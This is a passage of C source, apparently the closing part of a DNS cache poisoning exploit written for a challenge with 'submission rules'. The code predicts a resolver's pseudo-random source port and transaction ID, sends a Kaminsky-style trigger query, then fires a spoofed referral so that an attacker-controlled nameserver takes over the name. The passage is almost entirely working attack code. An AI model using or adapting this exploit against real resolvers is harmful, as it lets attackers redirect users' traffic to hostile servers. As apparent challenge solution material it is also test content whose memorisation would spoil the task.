        }

        /* Phase 5: the NEXT PRNG consumers are the trigger query's
         * outbound UDP source port and TXID. */
#if PORT_DRAWN_FIRST
        o_port = prng_next(st);
        o_txid = prng_next(st);
#else
        o_txid = prng_next(st);
        o_port = prng_next(st);
#endif
        port = output_to_port(o_port);
        txid = (u16)(o_txid & 0xFFFFu);

        /* Fire the Kaminsky trigger from the SAME 4-tuple. */
        {
            u8 q[300];
            size_t qlen;
            struct sockaddr_in to;

            idctr++;
            qlen = build_query(q, idctr, target_name,
                               (u16)UNASSIGNED_QTYPE);
            memset(&to, 0, sizeof(to));
            to.sin_family = AF_INET;
            to.sin_port = htons((uint16_t)RESOLVER_PORT);
            memcpy(&to.sin_addr.s_addr, RESOLVER_IP, 4u);
            if (sendto(s, q, qlen, 0, (struct sockaddr *)&to,
                       sizeof(to)) != (ssize_t)qlen) {
                continue;
            }
        }

        /* Let the resolver's outbound query reach the wire, then spoof. */
        if (usleep((useconds_t)SPOOF_DELAY_US) != 0) {
            continue; /* interrupted sleep: timing no longer trustworthy */
        }
        if (send_spoof(raw, txid, port, target_name) != 0) {
            continue;
        }

        /* The referral is out; attacker-ns finishes the job (packet #2).
         * No verification probes: exit quietly per the submission rules. */
        close(raw);
        close(s);
        return EXIT_SUCCESS;
    }

    close(raw);
    close(s);
    /* Submission rule: exit code 0 regardless of outcome. */
    return EXIT_SUCCESS;
}